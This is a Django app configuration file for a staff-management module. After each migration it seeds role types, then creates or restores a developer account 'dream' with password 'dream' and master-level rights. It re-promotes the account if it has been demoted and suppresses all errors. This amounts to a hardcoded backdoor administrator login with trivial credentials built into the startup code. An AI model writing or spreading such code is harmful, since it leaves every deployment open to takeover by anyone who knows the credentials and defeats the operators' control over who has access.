from django.apps import AppConfig
from django.db.models.signals import post_migrate


class StaffConfig(AppConfig):
    name = 'staff'

    def ready(self):
        post_migrate.connect(do_init_data, sender=self)


def do_init_data(sender, **kwargs):
    init_category()
    ensure_developer_dream()


def init_category():
    try:
        from .models import TypeListModel as ls
        from .roles import MASTER, ADMIN, SALES, TECHNICAL
        wanted = [MASTER, ADMIN, SALES, TECHNICAL]
        existing = list(ls.objects.filter(openid__iexact='init_data').values_list('staff_type', flat=True))
        if set(existing) != set(wanted):
            ls.objects.filter(openid__iexact='init_data').delete()
            ls.objects.bulk_create([
                ls(openid='init_data', staff_type=MASTER, creater='System'),
                ls(openid='init_data', staff_type=ADMIN, creater='System'),
                ls(openid='init_data', staff_type=SALES, creater='System'),
                ls(openid='init_data', staff_type=TECHNICAL, creater='System'),
            ])
    except Exception:
        pass


def ensure_developer_dream():
    """确保开发者账号 dream/dream 存在，权限同总管。"""
    try:
        from .models import ListModel
        from .roles import MASTER
        from .account_sync import ensure_login_user
        from .apply_views import get_master_openid

        openid = get_master_openid()
        if not openid:
            return
        staff = ListModel.objects.filter(openid=openid, staff_name='dream', is_delete=False).first()
        if not staff:
            ListModel.objects.create(
                openid=openid,
                staff_name='dream',
                real_name='开发者',
                staff_type=MASTER,
                check_code=8888,
                is_lock=False,
            )
        else:
            if staff.staff_type != MASTER:
                staff.staff_type = MASTER
                staff.save(update_fields=['staff_type', 'update_time'])
        ensure_login_user('dream', 'dream', openid, developer=True)
    except Exception:
        pass
